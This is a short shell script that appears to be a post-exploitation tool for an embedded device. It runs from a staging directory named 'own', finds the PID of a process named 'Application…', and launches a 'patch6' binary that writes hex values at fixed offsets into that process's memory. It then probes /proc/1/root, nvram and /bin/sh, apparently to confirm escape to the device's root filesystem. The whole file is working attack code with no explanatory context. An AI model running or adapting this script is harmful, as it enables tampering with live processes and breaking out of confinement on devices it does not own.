#!/tmp/own/busybox sh
BB=/tmp/own/busybox
P=$$
N=0
APP=""
while [ $N -lt 12 ] && [ -n "$P" ] && [ "$P" != 0 ]; do
  C=$($BB cat /proc/$P/comm 2>/dev/null)
  if [ -z "$C" ]; then APP=$P; break; fi
  case "$C" in Application*) APP=$P; break;; esac
  PP=$($BB awk '{print $4}' /proc/$P/stat 2>/dev/null)
  [ "$PP" = "$P" ] && break
  P=$PP
  N=$((N+1))
done
echo "APP=$APP"
$BB chmod 755 /tmp/own/patch6
/tmp/own/patch6 $APP 0x4174a 0x2501ead8 0x2500ead8 0x7c974 0xbd102000 0xbd104620 &
$BB sleep 22
echo "PATCH-DONE-DIAG"
echo "== proc pids =="
ls /proc | $BB grep -E '^[0-9]+$' | $BB sort -n | $BB head -8
echo "== proc/1 =="
ls -la /proc/1/root 2>&1 | $BB head -3
echo "== root nvram =="
ls /proc/1/root/nvram 2>&1 | $BB head -6
echo "== root bin/sh =="
ls -la /proc/1/root/bin/sh 2>&1 | $BB head -2
echo "=== RECON-DONE"
